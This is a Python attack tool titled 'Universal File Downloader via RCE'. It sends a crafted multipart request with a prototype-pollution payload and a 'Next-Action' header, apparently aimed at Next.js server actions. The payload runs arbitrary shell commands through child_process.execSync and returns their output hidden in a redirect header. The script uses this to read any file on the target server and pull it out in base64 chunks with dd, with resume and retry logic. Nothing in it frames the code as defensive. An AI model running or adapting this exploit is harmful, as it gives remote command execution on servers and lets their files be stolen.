#!/usr/bin/env python3
"""
Universal File Downloader via RCE - with resume support
"""

import asyncio
import sys
import json
import base64
import re
from urllib.parse import unquote
import aiohttp
import os
from pathlib import Path

async def execute_rce(rce_target, command, timeout=60):
    """Execute command via RCE"""

    wrapped = f"echo {base64.b64encode(command.encode()).decode()} | base64 -d | bash 2>&1 | base64 -w 0"

    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{wrapped}').toString().trim();"
        f";throw Object.assign(new Error('NEXT_REDIRECT'),"
        f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
    )

    part0 = json.dumps({
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then":"$B1337"}',
        "_response": {
            "_prefix": prefix,
            "_chunks": "$Q2",
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })

    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    body_parts = [
        boundary + "\r\n",
        'Content-Disposition: form-data; name="0"\r\n\r\n',
        part0 + "\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="1"\r\n\r\n',
        '"$@0"\r\n',
        boundary + "\r\n",
        'Content-Disposition: form-data; name="2"\r\n\r\n',
        "[]\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="3"\r\n\r\n',
        '{\"\\"\"$$\":{{}}\r\n',
        boundary + "--"
    ]
    body = "".join(body_parts)

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary[2:]}",
        "Next-Action": "x",
    }

    client_timeout = aiohttp.ClientTimeout(total=timeout)
    connector = aiohttp.TCPConnector(force_close=True)

    async with aiohttp.ClientSession(timeout=client_timeout, connector=connector) as session:
        async with session.post(
            rce_target,
            data=body.encode("utf-8"),
            headers=headers,
            ssl=False,
            allow_redirects=False,
        ) as resp:
            redirect = resp.headers.get('x-action-redirect', '')
            if '?a=' in redirect:
                match = re.search(r'\?a=([A-Za-z0-9+/=]+)', redirect)
                if match:
                    b64_result = unquote(match.group(1))
                    try:
                        result = base64.b64decode(b64_result).decode('utf-8', errors='ignore')
                        return result.strip()
                    except:
                        return None
            return None

async def download_with_resume(rce_target, remote_path, output_path, chunk_size=4000):
    """Download file with auto-resume capability"""

    print(f"📥 Downloading: {remote_path}")
    print(f"💾 Saving to: {output_path}")
    print()

    # Get file size
    size_cmd = f"wc -c < {remote_path}"
    size_result = await execute_rce(rce_target, size_cmd)

    if not size_result or not size_result.isdigit():
        print(f"❌ Could not get file size")
        print(f"   Maybe file doesn't exist?")
        print()
        print("Check if file exists:")
        print(f"   ls -lh {remote_path}")
        return False

    total_size = int(size_result)
    num_chunks = (total_size + chunk_size - 1) // chunk_size

    print(f"File size: {total_size:,} bytes ({total_size/1024/1024:.2f} MB)")
    print(f"Total chunks: {num_chunks} (chunk size: {chunk_size:,} bytes)")
    print()

    # Check existing file
    start_chunk = 0
    if os.path.exists(output_path):
        existing_size = os.path.getsize(output_path)
        start_chunk = existing_size // chunk_size

        if existing_size == total_size:
            print(f"✅ File already complete! ({existing_size:,} bytes)")
            return True

        progress_pct = (existing_size / total_size * 100)
        print(f"📂 Found existing file: {existing_size:,} bytes ({progress_pct:.1f}%)")
        print(f"✅ Resuming from chunk {start_chunk + 1}/{num_chunks}")
        print()
    else:
        print(f"📝 Starting fresh download")
        print()

    # Open file in append mode
    mode = 'ab' if os.path.exists(output_path) else 'wb'

    try:
        with open(output_path, mode) as f:
            for i in range(start_chunk, num_chunks):
                offset = i * chunk_size

                chunk_cmd = f"dd if={remote_path} bs=1 skip={offset} count={chunk_size} 2>/dev/null | base64 -w 0"

                progress = (i + 1) / num_chunks * 100
                print(f"[{i+1}/{num_chunks}] {progress:.1f}% | Bytes {offset:,}-{min(offset+chunk_size, total_size):,}...", end=" ", flush=True)

                retry_count = 0
                max_retries = 3

                while retry_count < max_retries:
                    chunk_b64 = await execute_rce(rce_target, chunk_cmd, timeout=40)

                    if chunk_b64:
                        try:
                            chunk_data = base64.b64decode(chunk_b64)
                            f.write(chunk_data)
                            f.flush()  # Ensure it's written
                            print(f"✓ ({len(chunk_data)} bytes)")
                            break
                        except Exception as e:
                            print(f"✗ decode error, ", end="")
                            retry_count += 1
                    else:
                        print(f"✗ no data, ", end="")
                        retry_count += 1

                    if retry_count < max_retries:
                        print(f"retry {retry_count}...", end=" ", flush=True)
                        await asyncio.sleep(1)

                if retry_count >= max_retries:
                    print(f"✗ FAILED after {max_retries} retries")
                    current_size = os.path.getsize(output_path)
                    print()
                    print(f"⚠️  Download interrupted at {current_size:,} bytes ({current_size/total_size*100:.1f}%)")
                    print(f"📍 Resume position: chunk {i+1}/{num_chunks}")
                    print()
                    print("To resume, run the same command again!")
                    return False

                await asyncio.sleep(0.3)
    except KeyboardInterrupt:
        current_size = os.path.getsize(output_path)
        print()
        print()
        print(f"⚠️  Download interrupted by user at {current_size:,} bytes ({current_size/total_size*100:.1f}%)")
        print()
        print("To resume, run the same command again!")
        return False

    final_size = os.path.getsize(output_path)
    print()
    print(f"✅ Download complete: {final_size:,} bytes ({final_size/1024/1024:.2f} MB)")

    # Verify size
    if final_size == total_size:
        print(f"✅ Size verified!")
    else:
        print(f"⚠️  Size mismatch: expected {total_size:,}, got {final_size:,}")

    return True

async def main():
    if len(sys.argv) < 3:
        print("="*80)
        print("📥 UNIVERSAL FILE DOWNLOADER VIA RCE")
        print("="*80)
        print()
        print("Usage:")
        print("  python universal_download.py <rce_target> <remote_file> [local_file] [chunk_size]")
        print()
        print("Arguments:")
        print("  rce_target   - RCE endpoint URL")
        print("  remote_file  - Path to file on remote server")
        print("  local_file   - Local output filename (optional, default: same as remote)")
        print("  chunk_size   - Bytes per chunk (optional, default: 4000)")
        print()
        print("Examples:")
        print("  # Download with auto-generated local filename")
        print("  python infrastructure/universal_download.py https://target.example /tmp/data.json")
        print()
        print("  # Download with custom local filename")
        print("  python infrastructure/universal_download.py https://target.example /tmp/data.json my_data.json")
        print()
        print("  # Download with custom chunk size (larger = faster but less reliable)")
        print("  python infrastructure/universal_download.py https://target.example /tmp/data.json my_data.json 8000")
        print()
        print("Features:")
        print("  ✅ Auto-resume if interrupted (Ctrl+C or error)")
        print("  ✅ 3 retries per chunk")
        print("  ✅ Progress saved after each chunk")
        print("  ✅ Progress percentage display")
        print("  ✅ Size verification")
        print()
        sys.exit(1)

    rce_target = sys.argv[1]
    remote_file = sys.argv[2]

    # Local file: use provided or extract from remote path
    if len(sys.argv) >= 4:
        output_file = sys.argv[3]
    else:
        output_file = Path(remote_file).name

    # Chunk size: use provided or default 4000
    if len(sys.argv) >= 5:
        chunk_size = int(sys.argv[4])
    else:
        chunk_size = 4000

    print("="*80)
    print("📥 UNIVERSAL FILE DOWNLOADER")
    print("="*80)
    print()
    print(f"RCE Target: {rce_target}")
    print(f"Remote file: {remote_file}")
    print(f"Local file: {output_file}")
    print(f"Chunk size: {chunk_size:,} bytes")
    print()
    print("="*80)
    print()

    success = await download_with_resume(rce_target, remote_file, output_file, chunk_size)

    if success:
        print()
        print("="*80)
        print("✅ SUCCESS!")
        print("="*80)
        print()
        print(f"File saved: {output_file}")
        print()

        # Auto-detect file type and suggest commands
        if output_file.endswith('.json'):
            print("View file:")
            print(f"  cat {output_file} | jq '.' | head -50")
            print()
            print("Search in file:")
            print(f"  cat {output_file} | jq '.test.runtimeconfigs'")
        elif output_file.endswith(('.tar', '.tar.gz', '.tgz')):
            print("Extract archive:")
            print(f"  tar -xzf {output_file}")
        else:
            print("View file:")
            print(f"  head -50 {output_file}")
    else:
        print()
        print("="*80)
        print("⚠️  INTERRUPTED")
        print("="*80)
        print()
        print("To resume, run the same command again:")
        print(f"  python universal_download.py {rce_target} {remote_file} {output_file} {chunk_size}")

if __name__ == "__main__":
    asyncio.run(main())
